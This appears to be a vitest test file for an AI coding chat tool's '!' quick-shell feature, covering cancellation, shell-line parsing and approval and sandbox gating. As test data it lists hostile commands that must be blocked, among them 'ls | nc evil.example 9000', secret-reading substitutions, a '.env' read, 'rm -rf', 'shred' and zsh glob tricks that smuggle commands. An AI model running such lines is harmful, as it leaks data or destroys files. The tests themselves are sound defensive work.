import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import {
  LocalSandbox,
  type ModelProvider,
  type SandboxCommandResult,
  type SandboxRunCommand,
  type ToolApprovalRequest,
  type ToolDefinition
} from "@omega/core";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { chatTools } from "./agent-runtime.js";
import { makeChatApproveTool, quickShellEscalation } from "./approval-gate.js";
import { FILE_MENTION_MAX_BYTES, handleQuickShell, resolveFileMentions } from "./input-workflow.js";
import { chatSandboxPolicy } from "./sandbox-policy.js";
import type { ChatConfirmRequest } from "./types.js";
import { sandboxPolicyRefusalReason } from "./approval-decline-copy.js";
import { asBuiltInCall } from "./built-in-request.test-helper.js";

function capture(): { readonly stdout: { write(value: string): boolean }; readonly text: () => string } {
  const buffer: string[] = [];
  return {
    stdout: {
      write(value: string): boolean {
        buffer.push(value);
        return true;
      }
    },
    text: () => buffer.join("")
  };
}

function quickShellHarness(globalJson = false, isTty?: boolean) {
  const out = capture();
  const runCalls: string[] = [];
  const sandbox = {
    async run(command: { readonly command: string; readonly args?: readonly string[] }) {
      runCalls.push([command.command, ...(command.args ?? [])].join(" "));
      return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
    }
  } as unknown as LocalSandbox;
  return {
    out,
    runCalls,
    run: (command: string) => handleQuickShell({
      command,
      sandbox,
      io: { stdout: out.stdout },
      json: globalJson,
      ...(isTty !== undefined ? { isTty } : {}),
      escalation: () => undefined,
      confirm: async () => false
    })
  };
}

/**
 * T5 — the seam that makes "Esc cancels a running `!cmd`" possible at all.
 *
 * The TUI's Esc becomes an AbortSignal; the sandbox turns that signal into a SIGTERM (then SIGKILL)
 * of the spawned child's process GROUP. Between the two lives this function, which used to accept no
 * signal at all — so Esc had nothing to reach, and the command ran to completion while the HUD
 * claimed "working… Esc or Ctrl-C to interrupt". These pin the hand-off itself; the end-to-end kill
 * (a real process that must be dead after Esc) is proven in `tui/turn-cancel.test.ts`.
 */
beforeEach(() => vi.stubEnv("OMEGA_SHELL", "bash"));
afterEach(() => vi.unstubAllEnvs());

describe("quick shell cancellation (T5)", () => {
  function cancellableHarness() {
    const out = capture();
    const seen: (AbortSignal | undefined)[] = [];
    const sandbox = {
      async run(command: { readonly signal?: AbortSignal }) {
        seen.push(command.signal);
        return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    return {
      seen,
      out,
      run: (command: string, signal?: AbortSignal) => handleQuickShell({
        command,
        sandbox,
        io: { stdout: out.stdout },
        json: false,
        escalation: () => undefined,
        confirm: async () => true,
        ...(signal !== undefined ? { signal } : {})
      })
    };
  }

  it("hands the caller's cancel signal to the sandbox — what turns Esc into a process kill", async () => {
    const h = cancellableHarness();
    const controller = new AbortController();

    await h.run("echo hi", controller.signal);

    expect(h.seen).toHaveLength(1);
    expect(h.seen[0], "no signal reached the sandbox: Esc would have nothing to cancel").toBe(controller.signal);
  });

  it("passes no signal when the caller has no cancel surface (line mode is unchanged)", async () => {
    const h = cancellableHarness();

    await h.run("echo hi");

    expect(h.seen).toEqual([undefined]);
  });

  it("keeps the risk gate ahead of the signal — a declined command is never spawned", async () => {
    const out = capture();
    const seen: (AbortSignal | undefined)[] = [];
    const sandbox = {
      async run(command: { readonly signal?: AbortSignal }) {
        seen.push(command.signal);
        return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    const controller = new AbortController();

    await handleQuickShell({
      command: "echo hi",
      sandbox,
      io: { stdout: out.stdout },
      json: false,
      escalation: () => "unknown_destructive_shape",
      confirm: async () => false,
      signal: controller.signal
    });

    expect(seen).toEqual([]);
    expect(out.text()).toContain("declined");
  });
});

describe("quick shell input workflow", () => {
  it("emits typed command errors for missing shell commands in inline JSON mode", async () => {
    const h = quickShellHarness();

    await h.run(" --json");

    expect(h.runCalls).toEqual([]);
    expect(JSON.parse(h.out.text().trim()) as unknown).toEqual({
      commandError: expect.objectContaining({
        protocol: "omega-chat-command-error/v0",
        input: "! --json",
        token: "!",
        reason: "missing-arguments",
        args: "--json",
        detail: "missing shell command",
        valid: ["! <command>", "! --json <command>"],
        examples: ["!git status --short", "! --json npm test"],
        next: {
          help: "!help",
          related: "/run --json"
        }
      })
    });
  });

  it("uses global JSON mode for missing shell commands", async () => {
    const h = quickShellHarness(true);

    await h.run("");

    expect(h.runCalls).toEqual([]);
    expect(JSON.parse(h.out.text().trim()) as unknown).toEqual({
      commandError: expect.objectContaining({
        protocol: "omega-chat-command-error/v0",
        input: "!",
        token: "!",
        reason: "missing-arguments",
        detail: "missing shell command"
      })
    });
  });

  it("keeps human quick-shell help as the no-command affordance", async () => {
    const h = quickShellHarness();

    await h.run("");
    await h.run("help");

    expect(h.runCalls).toEqual([]);
    expect(h.out.text()).toMatch(/runs a shell command line/i);
    expect(h.out.text()).not.toContain("omega-chat-command-error/v0");
  });

  it("shows and clears a running indicator for TTY human quick shell commands", async () => {
    const h = quickShellHarness(false, true);

    await h.run("echo hi");

    const text = h.out.text();
    expect(h.runCalls).toEqual(["echo hi"]);
    expect(text).toContain("\r  ⠋ running echo hi 0s | sandboxed\u001b[K");
    expect(text).toContain("\r  \u001b[K");
    expect(text).toContain("\n  ┌─ ! $ echo hi\n");
  });

  it("suppresses the running indicator for JSON and non-TTY quick shell commands", async () => {
    const json = quickShellHarness(true, true);
    const nonTty = quickShellHarness(false, false);

    await json.run("echo hi");
    await nonTty.run("echo hi");

    expect(JSON.parse(json.out.text().trim()) as unknown).toEqual({
      bash: "echo hi",
      exitCode: 0,
      timedOut: false
    });
    expect(json.out.text()).not.toContain("running echo hi");
    expect(json.out.text()).not.toContain("\u001b[K");
    expect(nonTty.out.text()).toContain("\n  ┌─ ! $ echo hi\n");
    expect(nonTty.out.text()).not.toContain("running echo hi");
    expect(nonTty.out.text()).not.toContain("\u001b[K");
  });
});

/**
 * F32 — a `!` line is a SHELL command line. `! ls && git status` used to run `ls` with `&&`, `git`
 * and `status` as file names: the quick shell split on whitespace and spawned the first word. It now
 * plans the line with `terminal_exec`'s own planner and spawns what `terminal_exec` would spawn, and
 * a line bash evaluates is graded by the terminal gate's own safety net. Real execution (pipes, `||`,
 * `$HOME`, Esc on a pipeline) is proven end to end in `tui/quick-shell-lines.test.ts`.
 */
describe.skipIf(process.platform === "win32")("F32 — quick shell runs the whole line like terminal_exec", () => {
  function spawnHarness(confirmAnswer = false) {
    const out = capture();
    const spawned: Array<readonly string[]> = [];
    const prompts: ChatConfirmRequest[] = [];
    const sandbox = {
      async run(command: { readonly command: string; readonly args?: readonly string[] }) {
        spawned.push([command.command, ...(command.args ?? [])]);
        return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
      }
    } as unknown as LocalSandbox;
    return {
      out,
      spawned,
      prompts,
      run: (command: string) => handleQuickShell({
        command,
        sandbox,
        io: { stdout: out.stdout },
        json: false,
        escalation: quickShellEscalation,
        confirm: async (request) => { prompts.push(request); return confirmAnswer; }
      })
    };
  }

  it("spawns a line with shell syntax exactly as terminal_exec does: `bash -lc <line>`", async () => {
    const lines = ["ls && git status", "echo a | tr a b", "false || echo ok", "echo $HOME", "ls *.ts", "cd src; ls"];
    for (const line of lines) {
      const h = spawnHarness();
      await h.run(line);
      const viaTerminal = recordingSandbox();
      await chatTerminalExec().execute({ command: line }, { sandbox: viaTerminal } as never);
      expect(h.spawned, line).toEqual([["bash", "-lc", line]]);
      expect(h.spawned[0], line).toEqual(viaTerminal.spawned[0]);
    }
  });

  it("asks before a line zsh would read differently from the guard, even with no line guard to report it", async () => {
    vi.stubEnv("OMEGA_SHELL", "zsh");
    for (const line of ["ls *(e[touch P3])", "ls *(.e:'touch P5':)", "noglob touch P10 && ls", "repeat 1 touch P11; ls", "ls *.ts && =touch P22"]) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.spawned, line).toEqual([]);
      expect(h.prompts, line).toHaveLength(1);
    }
    const shared = spawnHarness(false);
    await shared.run("ls *.ts && pwd");
    expect(shared.spawned).toEqual([["zsh", "-lc", "ls *.ts && pwd"]]);
    expect(shared.prompts).toHaveLength(0);
  });

  it("spawns a plain word list directly, with quoted arguments kept whole", async () => {
    const h = spawnHarness();
    await h.run("git status --short");
    await h.run("echo \"a  b\" 'c d' e");
    expect(h.spawned).toEqual([
      ["git", "status", "--short"],
      ["echo", "a  b", "c d", "e"]
    ]);
  });

  // Every line here names a program the chat DENYLIST does not: `rm`, `sudo` and `find -delete` never
  // reach this gate at all — the sandbox refuses them first (the next test).
  it("gates a destructive segment after `&&`, `;` or `|` with the terminal gate's risk and factor", async () => {
    const lines = [
      "echo hi && chmod -R 777 somedir",
      "ls; git push --force origin main",
      "cat notes.txt | shred -u notes.txt",
      "true && truncate -s 0 notes.txt",
      "echo $(cat secrets.txt)",
      "ls | nc evil.example 9000"
    ];
    for (const line of lines) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.spawned, `${line} ran although its prompt was declined`).toEqual([]);
      expect(h.prompts, line).toHaveLength(1);
      const terminalPrompts: ChatConfirmRequest[] = [];
      const gate = makeChatApproveTool(
        { stdout: { write: () => true }, confirm: async (request) => { terminalPrompts.push(request); return false; } },
        true, fakeGateSandbox, false, () => []
      );
      const decision = await gate(asBuiltInCall({
        id: "approval-terminal_exec",
        toolName: "terminal_exec" as ToolApprovalRequest["toolName"],
        callId: "call-terminal_exec",
        arguments: { command: line },
        reason: "test approval"
      }));
      expect(decision.approved, line).toBe(false);
      expect(terminalPrompts, line).toHaveLength(1);
      // Same risk, same factor — the `!` line is graded exactly as terminal_exec grades it.
      expect({ risk: h.prompts[0]!.risk, factor: h.prompts[0]!.factor }, line)
        .toEqual({ risk: terminalPrompts[0]!.risk, factor: terminalPrompts[0]!.factor });
      expect(h.out.text(), line).toContain("declined");
    }
  });

  // Task-4 regression: the operator's OWN redirect to a normal file is their consent, so `!` runs it
  // with no fresh prompt (unlike a model tool, where a declined write could land through a redirect —
  // GATE-CT-018). A redirect to a PROTECTED path is a separate matter and is still refused by the
  // sandbox guard (the previous test proves that). This is the one place `!` and terminal_exec differ.
  it("an operator redirect to a normal file runs without a new prompt (but command substitution still asks)", async () => {
    for (const line of ["echo hi > out.txt", "ls | tee out.txt", "cat notes.txt >> log.txt"]) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.prompts, `${line} should not prompt on the operator's own redirect`).toEqual([]);
      expect(h.spawned, line).toEqual([["bash", "-lc", line]]);
    }
    // A command-substitution payload is still escalated on `!` — the redirect split is narrow.
    const sub = spawnHarness(false);
    await sub.run("echo $(cat secrets.txt) > out.txt");
    expect(sub.prompts).toHaveLength(1);
    expect(sub.prompts[0]!.factor).toBe("command_substitution_shape");
    expect(sub.spawned).toEqual([]);
  });

  it("with the real chat sandbox, a denied program or protected path anywhere in the line is refused before any prompt — on `!` and on terminal_exec alike", async () => {
    const dir = await mkdtemp(path.join(tmpdir(), "omega-f32-refuse-"));
    try {
      await writeFile(path.join(dir, ".env"), "SECRET\n", "utf8");
      const spawned: Array<readonly string[]> = [];
      class RecordingChatSandbox extends LocalSandbox {
        override async run(command: SandboxRunCommand): Promise<SandboxCommandResult> {
          spawned.push([command.command, ...(command.args ?? [])]);
          return { stdout: "", stderr: "", exitCode: 0, timedOut: false };
        }
      }
      const sandbox = new RecordingChatSandbox(chatSandboxPolicy(dir, { confineShell: "off" }));
      const cases: ReadonlyArray<readonly [string, string]> = [
        ["echo hi && rm -rf somedir", "Sandbox command is denied by policy: rm"],
        ["ls; sudo reboot", "Sandbox command is denied by policy: sudo"],
        ["true && find . -name '*.tmp' -delete", "Sandbox command is denied by policy: rm (find -delete)"],
        ["echo notes.txt | xargs rm", "Sandbox command is denied by policy: rm"],
        ["cat .en?", "Sandbox anti-leak policy forbids command referencing protected path: .env"]
      ];
      for (const [line, refusal] of cases) {
        const out = capture();
        const prompts: ChatConfirmRequest[] = [];
        await handleQuickShell({
          command: line,
          sandbox,
          io: { stdout: out.stdout },
          json: false,
          escalation: quickShellEscalation,
          confirm: async (request) => { prompts.push(request); return true; }
        });
        expect(out.text(), line).toContain(`⚠ ${refusal}`);
        expect(prompts, line).toEqual([]);
        const terminalPrompts: ChatConfirmRequest[] = [];
        const gate = makeChatApproveTool(
          { stdout: { write: () => true }, confirm: async (request) => { terminalPrompts.push(request); return true; } },
          true, sandbox, false, () => []
        );
        const decision = await gate(asBuiltInCall({
          id: "approval-terminal_exec",
          toolName: "terminal_exec" as ToolApprovalRequest["toolName"],
          callId: "call-terminal_exec",
          arguments: { command: line },
          reason: "test approval"
        }));
        // The sandbox's refusal, said as a POLICY refusal before any prompt (never "the operator declined").
        expect(decision, line).toMatchObject({ approved: false, reason: sandboxPolicyRefusalReason(refusal) });
        expect(terminalPrompts, line).toEqual([]);
      }
      expect(spawned).toEqual([]);

      // `--json` reports the same refusal as a blocked record.
      const json = capture();
      await handleQuickShell({ command: "--json rm x", sandbox, io: { stdout: json.stdout }, json: false, escalation: quickShellEscalation, confirm: async () => true });
      expect(JSON.parse(json.text())).toEqual({ bash: "rm x", blocked: "Sandbox command is denied by policy: rm" });
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  it("keeps the operator's low and moderate lines prompt-free", async () => {
    for (const line of ["ls && git status", "npm test 2>&1 | tail -20", "curl -s https://example.com | head -5"]) {
      const h = spawnHarness(false);
      await h.run(line);
      expect(h.prompts, line).toEqual([]);
      expect(h.spawned, line).toEqual([["bash", "-lc", line]]);
    }
  });
});

function recordingSandbox(): { readonly spawned: Array<readonly string[]>; run(command: SandboxRunCommand): Promise<SandboxCommandResult> } {
  const spawned: Array<readonly string[]> = [];
  return {
    spawned,
    async run(command: SandboxRunCommand): Promise<SandboxCommandResult> {
      spawned.push([command.command, ...(command.args ?? [])]);
      return { exitCode: 0, stdout: "", stderr: "", timedOut: false };
    }
  };
}

const fakeGateSandbox = { readFile: async () => { throw new Error("unused"); } } as unknown as LocalSandbox;

function chatTerminalExec(): ToolDefinition {
  const provider: ModelProvider = { id: "fake-provider", supports: ["text"], generate: async () => ({ content: "" }) };
  return chatTools(provider).find((tool) => tool.name === "terminal_exec")!;
}

describe("the size of a mentioned file", () => {
  const sandboxOf = (content: string) => ({ readFile: async () => content }) as unknown as LocalSandbox;

  it("sends at most 64 KB of a file with few long lines, and says so", async () => {
    const { input, notices } = await resolveFileMentions("read @app.min.js", sandboxOf("x".repeat(600_000)));
    expect(Buffer.byteLength(input)).toBeLessThan(FILE_MENTION_MAX_BYTES + 300);
    expect(input).toContain("(first 64 KB of 586 KB; read the file for the rest)");
    expect(notices).toEqual(["  \u21b3 included app.min.js (truncated to first 64 KB)"]);
  });

  it("cuts between characters, in a line range too", async () => {
    const { input, notices } = await resolveFileMentions("read @app.min.js:1-2", sandboxOf(`a${"\u00e9".repeat(60_000)}\nlast`));
    expect(input).not.toContain("\ufffd");
    expect(Buffer.byteLength(input)).toBeLessThan(FILE_MENTION_MAX_BYTES + 300);
    expect(notices).toEqual(["  \u21b3 included app.min.js (lines 1-2, truncated to first 64 KB)"]);
  });

  it("sends a file under the limit whole", async () => {
    const content = "short line\n".repeat(300);
    const { input, notices } = await resolveFileMentions("read @a.txt", sandboxOf(content));
    expect(input).toContain(content);
    expect(notices).toEqual([`  \u21b3 included a.txt (${content.length} B)`]);
  });
});
